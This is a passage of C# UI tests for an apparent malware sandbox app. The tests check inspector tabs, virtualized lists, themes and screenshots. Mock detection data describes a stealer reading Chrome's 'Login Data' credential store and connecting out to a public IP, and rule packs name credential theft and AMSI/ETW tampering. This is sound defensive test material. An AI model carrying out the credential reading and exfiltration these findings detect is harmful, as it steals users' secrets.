            CaptureIfRequested(window, screenshotDir, "skeleton-inspector-report-light.png");
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "skeleton-inspector-report-dark.png");
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
            PumpUi(window);

            reportGate.TrySetResult();
            reportGate = null;
            await WaitUntilAsync(() => !viewModel.Inspector.ShowReportSkeleton && viewModel.Inspector.ShowReportReady, window);

            // 4. Graph tab: lazy mount into InspectorGraphView + BehaviorGraphCanvas renders.
            viewModel.Inspector.SelectTabGraphCommand.Execute(null);
            PumpUi(window);
            Assert.Single(inspectorView.GetVisualDescendants().OfType<InspectorGraphView>());
            BehaviorGraphCanvas graphCanvas = FindSingleDescendant<BehaviorGraphCanvas>(inspectorView);
            Assert.True(graphCanvas.IsEffectivelyVisible);

            // 5. Promoted table tabs: ProcessTree lazy-mounts ProcessTableView (keeping Files/Registry/Network/API unmounted), then Files mounts FileTableView + table skeleton!
            viewModel.Inspector.SelectTabProcessTreeCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            Assert.Single(eventsView.GetVisualDescendants().OfType<InspectorEventsProcessTableView>());
            Assert.Empty(eventsView.GetVisualDescendants().OfType<InspectorEventsFileTableView>());
            Assert.Empty(eventsView.GetVisualDescendants().OfType<InspectorEventsRegistryTableView>());
            Assert.Empty(eventsView.GetVisualDescendants().OfType<InspectorEventsNetworkTableView>());
            Assert.Empty(eventsView.GetVisualDescendants().OfType<InspectorEventsApiTableView>());
            Assert.Single(eventsView.GetVisualDescendants().OfType<InspectorEventsSignalTableView>());

            pageGate = new(TaskCreationOptions.RunContinuationsAsynchronously);
            viewModel.Inspector.SelectTabFilesCommand.Execute(null);
            PumpUi(window);
            InspectorEventsFileTableView fileTableView = FindSingleDescendant<InspectorEventsFileTableView>(eventsView);
            await WaitUntilAsync(() => viewModel.Inspector.ShowActiveTableSkeleton, window);
            Assert.True(fileTableView.FindControl<StackPanel>("FileTableSkeleton")!.IsVisible);
            Assert.False(viewModel.Inspector.ShowNoPagedFiles);

            CaptureIfRequested(window, screenshotDir, "skeleton-inspector-events-table-light.png");
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "skeleton-inspector-events-table-dark.png");
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
            PumpUi(window);

            pageGate.TrySetResult();
            pageGate = null;
            await WaitUntilAsync(() => !viewModel.Inspector.ShowActiveTableSkeleton && viewModel.Inspector.HasPagedFiles, window);

            // 7. Detail Drawer lazy mount + Raw Records structured skeleton.
            Assert.Empty(inspectorView.GetVisualDescendants().OfType<InspectorDetailDrawerView>());
            viewModel.Inspector.SelectFileRowCommand.Execute(viewModel.Inspector.PagedFiles[0]);
            PumpUi(window);
            InspectorDetailDrawerView drawerView = FindSingleDescendant<InspectorDetailDrawerView>(inspectorView);
            Assert.True(viewModel.Inspector.HasDetailDrawer);

            evidenceGate = new(TaskCreationOptions.RunContinuationsAsynchronously);
            viewModel.Inspector.SelectDrawerRawRecordsTabCommand.Execute(null);
            await WaitUntilAsync(() => viewModel.Inspector.ShowDrawerEvidenceSkeleton, window);
            Assert.True(drawerView.FindControl<StackPanel>("DrawerEvidenceSkeleton")!.IsVisible);
            CaptureIfRequested(window, screenshotDir, "skeleton-inspector-drawer-evidence-light.png");

            evidenceGate.TrySetResult();
            evidenceGate = null;
            await WaitUntilAsync(() => !viewModel.Inspector.ShowDrawerEvidenceSkeleton && viewModel.Inspector.HasDrawerEvidenceItems, window);

            // 8. Filter Dialog lazy-mounted ONLY while open and unmounted immediately on close.
            Assert.Empty(inspectorView.GetVisualDescendants().OfType<InspectorFilterDialogView>());
            viewModel.Inspector.OpenGlobalFilterDialogCommand.Execute(null);
            PumpUi(window);
            Assert.Single(inspectorView.GetVisualDescendants().OfType<InspectorFilterDialogView>());
            Assert.True(inspectorView.FindControl<Border>("InspectorFilterDialogBackdrop")!.IsVisible);

            viewModel.Inspector.CloseGlobalFilterDialogCommand.Execute(null);
            PumpUi(window);
            Assert.Empty(inspectorView.GetVisualDescendants().OfType<InspectorFilterDialogView>());

            // 9. Zero-leak teardown on leave + late in-flight IPC rejection via _sessionGeneration!
            pageGate = new(TaskCreationOptions.RunContinuationsAsynchronously);
            viewModel.Inspector.SelectTabRegistryCommand.Execute(null);
            PumpUi(window);

            viewModel.NavigateHomeCommand.Execute(null);
            PumpUi(window);

            Assert.Empty(window.GetVisualDescendants().OfType<InspectorView>());
            Assert.Empty(window.GetVisualDescendants().OfType<BehaviorGraphCanvas>());
            Assert.Null(overviewView.ActiveContextMenuForTesting);
            Assert.Empty(viewModel.Inspector.PagedFiles);
            Assert.Empty(viewModel.Inspector.PagedRegistry);
            Assert.Empty(viewModel.Inspector.GraphModel.Nodes);
            Assert.False(viewModel.Inspector.ShowActiveTableSkeleton);
            Assert.False(viewModel.Inspector.IsSummaryPending);

            // Complete late IPC after leave -> MUST NOT repopulate Inspector telemetry or re-arm skeletons!
            pageGate.TrySetResult();
            pageGate = null;
            await Task.Delay(50);
            PumpUi(window);
            Assert.Empty(viewModel.Inspector.PagedRegistry);
            Assert.False(viewModel.Inspector.ShowActiveTableSkeleton);

            // 9b. Return visit to Overview after _hasLoadedOverviewOnce == true (with _hasAttemptedOverviewLoad reset by
            //     ReleaseTransientData on leave) MUST NOT blank out cached cards or re-trigger Overview skeleton!
            viewModel.Inspector.ReturnToOverviewCommand.Execute(null);
            PumpUi(window);
            viewModel.NavigateInspectorCommand.Execute(null);
            PumpUi(window);
            viewModel.NavigateHomeCommand.Execute(null);
            PumpUi(window);

            overviewGate = new(TaskCreationOptions.RunContinuationsAsynchronously);
            viewModel.NavigateInspectorCommand.Execute(null);
            PumpUi(window);
            Assert.False(viewModel.Inspector.IsOverviewPending);
            Assert.False(viewModel.Inspector.ShowOverviewSkeleton);
            Assert.True(viewModel.Inspector.ShowOverviewStage);
            Assert.Single(FindSingleDescendant<InspectorView>(window).GetVisualDescendants().OfType<InspectorOverviewView>());
            overviewGate.TrySetResult();
            overviewGate = null;
            viewModel.NavigateHomeCommand.Execute(null);
            PumpUi(window);

            // 10. Deep-link OpenSelectedInInspector from outside Inspector pre-selects detail mode BEFORE mounting InspectorView
            //     so InspectorOverviewView is NEVER unnecessarily mounted; CompositionVisual transition never sets Visual.OpacityProperty.
            viewModel.Sandboxes.SelectSandboxById(ReviewSandboxId);
            viewModel.Sandboxes.OpenSelectedInInspectorCommand.Execute(null);
            await WaitUntilAsync(() => viewModel.Inspector.ShowDetailStage, window);
            PumpUi(window);
            InspectorView reenteredView = FindSingleDescendant<InspectorView>(window);
            Assert.Empty(reenteredView.GetVisualDescendants().OfType<InspectorOverviewView>());
            Assert.Single(reenteredView.GetVisualDescendants().OfType<InspectorEventsView>());
            Assert.False(reenteredView.IsSet(Visual.OpacityProperty));
            Assert.Equal(1.0, reenteredView.Opacity, precision: 2);

            // Rapid top-level page switches (Sandboxes <-> Apps <-> Home) must never leave Visual.OpacityProperty set as LocalValue.
            viewModel.NavigateSandboxesCommand.Execute(null);
            PumpUi(window);
            SandboxesView rapidSandboxes = FindSingleDescendant<SandboxesView>(window);
            Assert.False(rapidSandboxes.IsSet(Visual.OpacityProperty));
            Assert.Equal(1.0, rapidSandboxes.Opacity, precision: 2);
            viewModel.NavigateAppsCommand.Execute(null);
            PumpUi(window);
            AppsView rapidApps = FindSingleDescendant<AppsView>(window);
            Assert.False(rapidApps.IsSet(Visual.OpacityProperty));
            Assert.Equal(1.0, rapidApps.Opacity, precision: 2);
            viewModel.NavigateHomeCommand.Execute(null);
            PumpUi(window);

            viewModel.Settings.EnableAnimations = false;
            PumpUi(window);
            Assert.Contains("NoAnimations", window.Classes);
            viewModel.NavigateInspectorCommand.Execute(null);
            await WaitUntilAsync(() => viewModel.Inspector.ShowDetailStage, window);
            InspectorView noAnimView = FindSingleDescendant<InspectorView>(window);
            Assert.False(noAnimView.IsSet(Visual.OpacityProperty));
            Assert.Equal(1.0, noAnimView.Opacity, precision: 2);
        }
        finally
        {
            overviewGate?.TrySetCanceled();
            summaryGate?.TrySetCanceled();
            analysisGate?.TrySetCanceled();
            reportGate?.TrySetCanceled();
            pageGate?.TrySetCanceled();
            evidenceGate?.TrySetCanceled();
            SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
            window.AllowExit = true;
            window.Close();
        }
    }

    [AvaloniaFact]
    public async Task InspectorVirtualizationZeroDetachRecyclingReportFindingsAndMotionStyleHostEndToEndAsync()
    {
        string? screenshotDir = Environment.GetEnvironmentVariable("SANDVISOR_CAPTURE_SCREENSHOTS");
        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
        SandvisorStateDocument seed = CreateSeedState("zh-CN");
        var backend = new RecordingBackendClient(seed, CreateSeedRunning());
        DateTimeOffset t0 = DateTimeOffset.UtcNow.AddMinutes(-10);

        var processes = new List<TelemetryProcessRecord>(600)
        {
            new(1000, 0, "setup.exe", @"C:\Sandbox\setup.exe", @"C:\Sandbox\setup.exe /S", t0, IsAlive: true, IsTrackedRoot: true, ProcessStartKey: 1000),
        };
        for (int i = 1; i < 600; i++)
        {
            int pid = 1000 + i;
            int ppid = 1000 + (i < 15 ? 0 : (i - 1) / 3);
            processes.Add(new TelemetryProcessRecord(
                ProcessId: pid,
                ParentProcessId: ppid,
                ImageName: i % 5 == 0 ? $"worker_{i:000}.exe" : $"helper_{i:000}.exe",
                ImagePath: $@"C:\Sandbox\bin\proc_{i:000}.exe",
                CommandLine: $@"proc_{i:000}.exe --stage {i % 4}",
                StartedAtUtc: t0.AddMilliseconds(i * 120),
                IsAlive: i % 3 != 0,
                ProcessStartKey: (ulong)pid,
                ParentProcessStartKey: (ulong)ppid,
                CreationMethod: i % 29 == 0 ? "RemoteThread" : null,
                CreatorProcessId: i % 29 == 0 ? ppid : 0));
        }

        var files = new List<TelemetryFileEvent>(600);
        for (int i = 0; i < 600; i++)
        {
            files.Add(new TelemetryFileEvent(
                Sequence: i + 1,
                TimestampUtc: t0.AddMilliseconds(i * 80),
                Action: i % 9 == 0 ? "Deleted" : "Created",
                Path: $@"C:\Users\admin\AppData\Local\Temp\Drop{i % 12}\artifact_{i:000}.dll",
                ProcessName: $"worker_{(i % 40) + 1:000}.exe",
                ProcessId: 1001 + (i % 40),
                SizeBytes: 8192 + (i * 64),
                Sha256: $"{i:x64}",
                CanExtract: i % 9 != 0));
        }

        backend.SetTelemetry(
            ReviewSandboxId,
            new SandboxTelemetrySnapshot(ReviewSandboxId, "7-Zip Review Lab", true, true, false, null, processes, files, [], [], 600));

        var findings = new List<DetectionFindingDto>(120);
        for (int i = 0; i < 120; i++)
        {
            AstaRuleLayer layer = (i % 4) switch
            {
                0 => AstaRuleLayer.Specific,
                1 => AstaRuleLayer.ApiHook,
                2 => AstaRuleLayer.Generic,
                _ => AstaRuleLayer.Custom,
            };
            TelemetrySignalSeverity sev = i % 3 == 0
                ? TelemetrySignalSeverity.Critical
                : i % 3 == 1 ? TelemetrySignalSeverity.Medium : TelemetrySignalSeverity.Low;
            findings.Add(new DetectionFindingDto(
                $"finding-{i:000}",
                1,
                layer,
                $"rule.perf.{i:000}",
                "injection",
                $"target_{i:000}.dll",
                sev,
                TelemetryTrustLevel.GuestReported,
                $"Suspicious Behavior Finding #{i:000}",
                $"Detailed behavior telemetry evidence for finding #{i:000}",
                [$"T{1050 + (i % 20)}"],
                (i % 5) + 1,
                t0.AddSeconds(i),
                t0.AddSeconds(i + 1),
                $"worker_{(i % 20) + 1:000}.exe",
                1001 + (i % 20),
                i < 2,
                [$"Evidence record #{i:000}"]));
        }

        backend.SetDetectionAnalysis(ReviewSandboxId, new DetectionAnalysisResponse(
            SandboxId: ReviewSandboxId,
            BootSeq: 1,
            AnalysisRevision: 10,
            HasData: true,
            IsLegacyUnscored: false,
            CurrentSafetyScore: 34,
            LowestSafetyScore: 34,
            LowestSafetyScoreElapsedSec: 45.0,
            Verdict: DetectionVerdict.Malicious,
            HardCeiling: 100,
            HasCoverageGap: false,
            CoverageGapReason: null,
            ActiveElapsedSec: 60.0,
            BenignRadarAxes: [new("installer", 20)],
            MaliciousRadarAxes: [new("loader", 85)],
            AttckHits: [new("T1055", "Defense Evasion", TelemetrySignalSeverity.Critical, 4, ["finding-000"])],
            Slices: [new DetectionSliceDto(0, t0, t0.AddSeconds(60), 60.0, 34, 120, false, null, "Malicious", [])],
            Findings: findings,
            ActiveDecisionModelName: "Built-in Offline Baseline",
            IsUsingOfflineBaseline: true));

        backend.SetDetectionReport(ReviewSandboxId, new DetectionReportResponse(
            SandboxId: ReviewSandboxId,
            ReportRevision: 1,
            HasReport: true,
            CanGenerateInterim: true,
            CooldownRemainingSeconds: 0,
            IsGenerationInProgress: false,
            LatestReport: new DetectionReportDto(
                ReportId: 1,
                BootSeq: 1,
                GeneratedUtc: t0.AddSeconds(61),
                ReportKind: DetectionReportKind.Final,
                IsInterim: false,
                IsStaleAfterOfflineScan: false,
                ModelProfileId: null,
                ModelDisplayName: "Built-in Deterministic Summary",
                IsDeterministicFallback: true,
                FallbackReason: null,
                FinalSafetyScore: 34,
                LowestSafetyScore: 34,
                Verdict: DetectionVerdict.Malicious,
                Kpi: new DetectionReportKpiDto(34, 34, 45.0, 60.0, 120, 40, 20, 50, 600, 600, 10, false, false),
                ExecutiveSummary: "Automated stress verification report with 120 virtualized findings.",
                Sections: [new("Execution Overview", "Root setup spawned a deep process tree and dropped artifacts.")],
                SummaryParagraphs: ["Automated stress verification report with 120 virtualized findings."],
                CitedFindingIds: ["finding-000", "finding-001"],
                RecommendedActions: ["Review process tree and extracted artifacts."])));

        using var rail = new RecordingRailSessionController();
        using var viewModel = new MainViewModel(backend, rail);
        viewModel.Inspector.SearchDebounceDelay = TimeSpan.Zero;
        viewModel.Inspector.SetSkeletonTimingsForTesting(TimeSpan.FromMilliseconds(500), TimeSpan.Zero);

        var window = new MainWindow(viewModel, ownsViewModel: false, enableBackgroundPolling: false)
        {
            Width = 1160,
            Height = 700,
        };
        window.Show();

        try
        {
            await viewModel.RefreshStateAsync();
            PumpUi(window);

            // 1. MotionStyleHost dynamically attaches/detaches motion styles when NoAnimations toggles.
            int stylesCountWithMotion = window.Styles.Count;
            Assert.True(MotionStyleHost.AreMotionStylesAttached(window));
            viewModel.Settings.EnableAnimations = false;
            PumpUi(window);
            Assert.Contains("NoAnimations", window.Classes);
            Assert.False(MotionStyleHost.AreMotionStylesAttached(window));
            Assert.True(window.Styles.Count < stylesCountWithMotion);
            viewModel.Settings.EnableAnimations = true;
            PumpUi(window);
            Assert.DoesNotContain("NoAnimations", window.Classes);
            Assert.True(MotionStyleHost.AreMotionStylesAttached(window));
            Assert.Equal(stylesCountWithMotion, window.Styles.Count);

            viewModel.NavigateInspectorCommand.Execute(null);
            PumpUi(window);
            viewModel.Inspector.OpenSandboxDetailCommand.Execute(
                viewModel.Inspector.Sandboxes.Single(static s => s.SandboxId == ReviewSandboxId));
            await WaitUntilAsync(() => viewModel.Inspector.ShowAnalysisActive, window);

            // 2. Report tab virtualizes 120 findings via ViewportVirtualizedItemsControl inside ReportReadyScrollViewer.
            viewModel.Inspector.SelectTabReportCommand.Execute(null);
            await WaitUntilAsync(() => viewModel.Inspector.ShowReportReady, window);
            PumpUi(window);

            InspectorReportView reportView = FindSingleDescendant<InspectorReportView>(window);
            ViewportVirtualizedItemsControl findingsControl = Assert.IsType<ViewportVirtualizedItemsControl>(
                reportView.FindControl<ViewportVirtualizedItemsControl>("ReportFindingsList"));
            ScrollViewer reportScroll = Assert.IsType<ScrollViewer>(
                reportView.FindControl<ScrollViewer>("ReportReadyScrollViewer"));
            Assert.Equal(120, viewModel.Inspector.FilteredReportFindings.Count);
            List<Button> visibleCardsBefore = findingsControl
                .GetVisualDescendants()
                .OfType<Button>()
                .Where(static b => b.Classes.Contains("FindingCard") && b.IsVisible)
                .ToList();
            Assert.InRange(visibleCardsBefore.Count, 1, 30);

            CaptureIfRequested(window, screenshotDir, "perf-report-1160-light.png");

            // Scroll down into findings list and verify realized range updates without realizing all 120 cards.
            string expectedBottomFindingId = viewModel.Inspector.FilteredReportFindings[^1].FindingId;
            reportScroll.Offset = new Vector(0, Math.Max(0, reportScroll.Extent.Height - reportScroll.Viewport.Height));
            PumpUi(window);
            List<Button> visibleCardsBottom = findingsControl
                .GetVisualDescendants()
                .OfType<Button>()
                .Where(static b => b.Classes.Contains("FindingCard") && b.IsVisible)
                .ToList();
            Assert.InRange(visibleCardsBottom.Count, 1, 30);
            Assert.Contains(
                visibleCardsBottom,
                b => b.DataContext is InspectorReportFindingRow row && row.FindingId == expectedBottomFindingId);

            // Clicking a virtualized finding card opens the Detail Drawer.
            var bottomRow = Assert.IsType<InspectorReportFindingRow>(visibleCardsBottom[^1].DataContext);
            viewModel.Inspector.OpenReportFindingDetailCommand.Execute(bottomRow);
            PumpUi(window);
            Assert.True(viewModel.Inspector.HasDetailDrawer);
            viewModel.Inspector.CloseDetailDrawerCommand.Execute(null);
            PumpUi(window);

            // Rule-layer filtering updates virtualized list cleanly.
            viewModel.Inspector.SetReportRuleFilterCommand.Execute("ApiHook");
            PumpUi(window);
            Assert.Equal(30, viewModel.Inspector.FilteredReportFindings.Count);
            viewModel.Inspector.SetReportRuleFilterCommand.Execute("All");
            PumpUi(window);
            Assert.Equal(120, viewModel.Inspector.FilteredReportFindings.Count);

            // 3. Artifacts tab uses RecyclingListBox + UniformVirtualizingStackPanel and captures screenshots.
            viewModel.Inspector.SelectTabArtifactsCommand.Execute(null);
            await WaitUntilAsync(() => viewModel.Inspector.PagedArtifacts.Count == 500, window);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "perf-artifacts-1160-light.png");

            // 4. ProcessTree tab (500 hierarchical rows) reuses containers across large jumps with ZERO logical/visual detaches.
            viewModel.Inspector.SelectTabProcessTreeCommand.Execute(null);
            await WaitUntilAsync(() => viewModel.Inspector.PagedProcesses.Count == 500, window);
            PumpUi(window);

            window.Width = 1920;
            window.Height = 1080;
            PumpUi(window);

            InspectorEventsProcessTableView procView = FindSingleDescendant<InspectorEventsProcessTableView>(window);
            RecyclingListBox procList = Assert.IsType<RecyclingListBox>(procView.FindControl<ListBox>("ProcessItemsList"));
            UniformVirtualizingStackPanel panel = Assert.IsType<UniformVirtualizingStackPanel>(procList.ItemsPanelRoot);
            ScrollViewer procScroll = Assert.IsType<ScrollViewer>(procList.Scroll ?? procList.FindDescendantOfType<ScrollViewer>()!);

            int initialRealized = panel.LastRealizedIndex - panel.FirstRealizedIndex + 1;
            Assert.InRange(initialRealized, 10, 40);

            CaptureIfRequested(window, screenshotDir, "perf-processtree-1920-light.png");

            // Warm jump to populate full panel pool, then verify zero detaches and zero template rebuilds on jump 3000 -> 6000.
            procScroll.Offset = new Vector(0, 3000);
            PumpUi(window);

            int logicalDetaches = 0;
            int visualDetaches = 0;
            var knownInnerRows = new HashSet<Border>(ReferenceEqualityComparer.Instance);
            foreach (Border b in procList.GetVisualDescendants().OfType<Border>().Where(static b => b.Classes.Contains("InspectorRow")))
            {
                knownInnerRows.Add(b);
                b.DetachedFromLogicalTree += (_, _) => logicalDetaches++;
                b.DetachedFromVisualTree += (_, _) => visualDetaches++;
            }

            procScroll.Offset = new Vector(0, 6000);
            PumpUi(window);

            int rebuiltInnerRows = 0;
            foreach (Border b in procList.GetVisualDescendants().OfType<Border>().Where(static b => b.Classes.Contains("InspectorRow")))
            {
                if (knownInnerRows.Add(b))
                {
                    rebuiltInnerRows++;
                }
            }

            Assert.Equal(0, logicalDetaches);
            Assert.Equal(0, visualDetaches);
            Assert.Equal(0, rebuiltInnerRows);
            Assert.True(panel.FirstRealizedIndex > 100);

            // Row selection & CollapseAll/ExpandAll continue working cleanly after recycling.
            InspectorProcessRow selectedProcRow = viewModel.Inspector.PagedProcesses[panel.FirstRealizedIndex];
            viewModel.Inspector.SelectedProcessRow = selectedProcRow;
            PumpUi(window);
            Assert.True(viewModel.Inspector.HasDetailDrawer);
            Assert.True(selectedProcRow.IsSelected);

            viewModel.Inspector.CollapseAllProcessesCommand.Execute(null);
            PumpUi(window);
            Assert.True(viewModel.Inspector.PagedProcesses.Count < 500);
            viewModel.Inspector.ExpandAllProcessesCommand.Execute(null);
            PumpUi(window);
            Assert.Equal(500, viewModel.Inspector.PagedProcesses.Count);

            // Dark theme screenshots at 1920x1080 (ProcessTree + Detail Drawer & Report).
            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "perf-processtree-drawer-1920-dark.png");

            viewModel.Inspector.CloseDetailDrawerCommand.Execute(null);
            viewModel.Inspector.SelectTabReportCommand.Execute(null);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "perf-report-1920-dark.png");

            viewModel.Inspector.SelectTabArtifactsCommand.Execute(null);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "perf-artifacts-1920-dark.png");
        }
        finally
        {
            SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
            window.AllowExit = true;
            window.Close();
        }
    }

    [AvaloniaFact]
    public async Task DetectionV4BehaviorContextCardAsyncRulePackPreviewAndLanguageSwitchLightDarkAsync()
    {
        string? screenshotDir = Environment.GetEnvironmentVariable("SANDVISOR_CAPTURE_SCREENSHOTS");
        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
        SandvisorStateDocument seed = CreateSeedState("zh-CN");
        var backend = new RecordingBackendClient(seed, CreateSeedRunning());
        DateTimeOffset t0 = DateTimeOffset.UtcNow.AddMinutes(-3);

        // Seed 6 Detection v4 built-in packs with PreviewJson omitted from LISTRULEPACKS to verify lazy GETRULEPACKPREVIEW!
        backend.RulePacks =
        [
            new("benign-profiles", "良性行为画像", AstaRuleLayer.Generic, true, true, 60, 0, "识别安装程序、浏览器与开发工具等正常活动", Version: "4.0.0", PreviewJson: null),
            new("windows-baseline", "Windows 行为基线", AstaRuleLayer.Generic, true, true, 145, 4, "启动项、服务、计划任务与系统脚本行为基线", Version: "4.0.0", PreviewJson: null),
            new("threat-behaviors", "威胁行为指标", AstaRuleLayer.Generic, true, true, 135, 8, "勒索加密、凭据窃取、挖矿与横向移动行为指标", Version: "4.0.0", PreviewJson: null),
            new("api-hooks", "用户态 API 与 Hook 规则", AstaRuleLayer.ApiHook, true, true, 84, 4, "进程注入、反分析、AMSI/ETW 篡改与令牌滥用规则", Version: "4.0.0", PreviewJson: null),
            new("kill-chains", "多阶段攻击链", AstaRuleLayer.Specific, true, true, 90, 12, "高精度多步行为序列与跨进程攻击链关联", Version: "4.0.0", PreviewJson: null),
            new("host-integrity", "主机完整性与离线差异校验", AstaRuleLayer.Specific, true, true, 30, 0, "WFP 网络隔离、内存提取与离线 VHDX 完整性校验", Version: "4.0.0", PreviewJson: null),
        ];

        backend.SetTelemetry(ReviewSandboxId, CreateRichTelemetrySnapshot(ReviewSandboxId, "Sample Analysis Lab", isRunning: true));

        var dualContextFindingZh = new DetectionFindingDto(
            FindingId: "f:1:3:SV.Chain.Stealer.EtwOnly:tree:1",
            BootSeq: 1,
            Layer: AstaRuleLayer.Specific,
            RuleId: "SV.Chain.Stealer.EtwBrowserCredExfil",
            GroupKey: "SV.Chain.Stealer.EtwOnly",
            ExecutionTreeGroup: "tree:1",
            Severity: TelemetrySignalSeverity.Critical,
            TrustLevel: TelemetryTrustLevel.GuestReported,
            Title: "非浏览器进程读取凭据库并外联（ETW 独立链路）",
            Detail: "非官方浏览器进程读取了 Chromium 或 Firefox 凭据数据库，随后在短时间内向公网地址发起外连，无需依赖 API Hook 即可识别窃密外泄行为。",
            AttckIds: ["T1555.003", "T1041"],
            Occurrences: 1,
            FirstUtc: t0,
            LastUtc: t0.AddSeconds(2),
            LeadActor: "stealer.exe",
            LeadPid: 4040,
            IsStrong: true,
            EvidenceSummaries:
            [
                @"file.read: C:\Users\SandvisorUser\AppData\Local\Google\Chrome\User Data\Default\Login Data",
                "network.observe: TCP 198.51.100.42:443 (outbound)",
            ],
            GroupTitle: "纯 ETW 浏览器凭据外泄链路",
            BenignContext: "合法的浏览器只读取自身配置目录中的凭据库；普通软件不会静默读取第三方浏览器的 Login Data 或 Local State 并立即外发数据。",
            MaliciousContext: "信息窃取木马在未启用深度 API 钩子时仍会通过文件读取与外网传输完成凭据盗取，属于高置信度恶意行为。");

        backend.SetDetectionAnalysis(ReviewSandboxId, new DetectionAnalysisResponse(
            SandboxId: ReviewSandboxId,
            BootSeq: 1,
            AnalysisRevision: 12,
            HasData: true,
            IsLegacyUnscored: false,
            CurrentSafetyScore: 28,
            LowestSafetyScore: 28,
            LowestSafetyScoreElapsedSec: 1.8,
            Verdict: DetectionVerdict.Malicious,
            HardCeiling: 30,
            HasCoverageGap: false,
            CoverageGapReason: null,
            ActiveElapsedSec: 12.0,
            BenignRadarAxes: [new("utility", 10)],
            MaliciousRadarAxes: [new("stealer", 92)],
            AttckHits: [new("T1555.003", "Credential Access", TelemetrySignalSeverity.Critical, 1, [dualContextFindingZh.FindingId])],
            Slices: [new DetectionSliceDto(0, t0, t0.AddSeconds(5), 5.0, 28, -72, false, null, "offline", [])],
            Findings: [dualContextFindingZh],
            ActiveDecisionModelName: "Built-in Offline Baseline",
            IsUsingOfflineBaseline: true));

        backend.SetDetectionReport(ReviewSandboxId, new DetectionReportResponse(
            SandboxId: ReviewSandboxId,
            ReportRevision: 1,
            HasReport: true,
            CanGenerateInterim: true,
            CooldownRemainingSeconds: 0,
            IsGenerationInProgress: false,
            LatestReport: new DetectionReportDto(
                ReportId: 1,
                BootSeq: 1,
                GeneratedUtc: t0.AddSeconds(12),
                ReportKind: DetectionReportKind.Final,
                IsInterim: false,
                IsStaleAfterOfflineScan: false,
                ModelProfileId: null,
                ModelDisplayName: "Built-in Deterministic Summary",
                IsDeterministicFallback: true,
                FallbackReason: null,
                FinalSafetyScore: 28,
                LowestSafetyScore: 28,
                Verdict: DetectionVerdict.Malicious,
                Kpi: new DetectionReportKpiDto(28, 28, 1.8, 12.0, 1, 1, 0, 0, 6, 4, 2, false, false),
                ExecutiveSummary: "检测到高置信度浏览器凭据读取并外联行为。",
                Sections: [new("关键发现", "stealer.exe 读取 Chrome 凭据存储并外连公网端点。")],
                SummaryParagraphs: ["检测到高置信度浏览器凭据读取并外联行为。"],
                CitedFindingIds: [dualContextFindingZh.FindingId],
                RecommendedActions: ["检查进程详情与网络连接记录。"])));

        using var rail = new RecordingRailSessionController();
        using var viewModel = new MainViewModel(backend, rail);
        viewModel.Inspector.SearchDebounceDelay = TimeSpan.Zero;
        viewModel.Inspector.SetSkeletonTimingsForTesting(TimeSpan.FromMilliseconds(500), TimeSpan.Zero);

        var window = new MainWindow(viewModel, ownsViewModel: false, enableBackgroundPolling: false)
        {
            Width = 1160,
            Height = 700,
        };
        window.Show();

        try
        {
            await viewModel.RefreshStateAsync();
            PumpUi(window);

            // 1. Navigate to Inspector -> Report -> click Finding card -> verify calm Behavior Context Card!
            viewModel.NavigateInspectorCommand.Execute(null);
            PumpUi(window);
            viewModel.Inspector.OpenSandboxDetailCommand.Execute(
                viewModel.Inspector.Sandboxes.Single(static s => s.SandboxId == ReviewSandboxId));
            await WaitUntilAsync(() => viewModel.Inspector.ShowAnalysisActive, window);

            viewModel.Inspector.SelectTabReportCommand.Execute(null);
            await WaitUntilAsync(() => viewModel.Inspector.ShowReportReady, window);
            PumpUi(window);

            InspectorReportFindingRow findingRow = Assert.Single(viewModel.Inspector.FilteredReportFindings);
            viewModel.Inspector.OpenReportFindingDetailCommand.Execute(findingRow);
            PumpUi(window);

            Assert.True(viewModel.Inspector.HasDetailDrawer);
            Assert.NotNull(viewModel.Inspector.SelectedDetail);
            Assert.True(viewModel.Inspector.SelectedDetail!.HasDetectionContextCard);
            Assert.True(viewModel.Inspector.SelectedDetail.HasDetectionBenignContext);
            Assert.True(viewModel.Inspector.SelectedDetail.HasDetectionMaliciousContext);

            InspectorView inspectorView = FindSingleDescendant<InspectorView>(window);
            InspectorDetailDrawerView drawerView = FindSingleDescendant<InspectorDetailDrawerView>(inspectorView);
            Border? contextCard = drawerView.FindControl<Border>("DetectionBehaviorContextCard");
            Assert.NotNull(contextCard);
            Assert.True(contextCard!.IsVisible);

            // Scroll the detail drawer so the calm Behavior Context Card (description + benign/malicious rows) is centered in view!
            ScrollViewer? drawerScroll = drawerView.FindControl<ScrollViewer>("DrawerScrollViewer");
            Assert.NotNull(drawerScroll);
            drawerScroll!.Offset = new Vector(0, 260);
            PumpUi(window);

            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "v4-drawer-context-card-light.png");

            // Dark theme capture
            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);
            drawerScroll.Offset = new Vector(0, 260);
            PumpUi(window);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "v4-drawer-context-card-dark.png");

            // Compact viewport capture (820x560)
            window.Width = 820;
            window.Height = 560;
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "v4-drawer-context-card-compact-dark.png", minWidth: 800, minHeight: 500);

            // Restore Light & 1160x700
            window.Width = 1160;
            window.Height = 700;
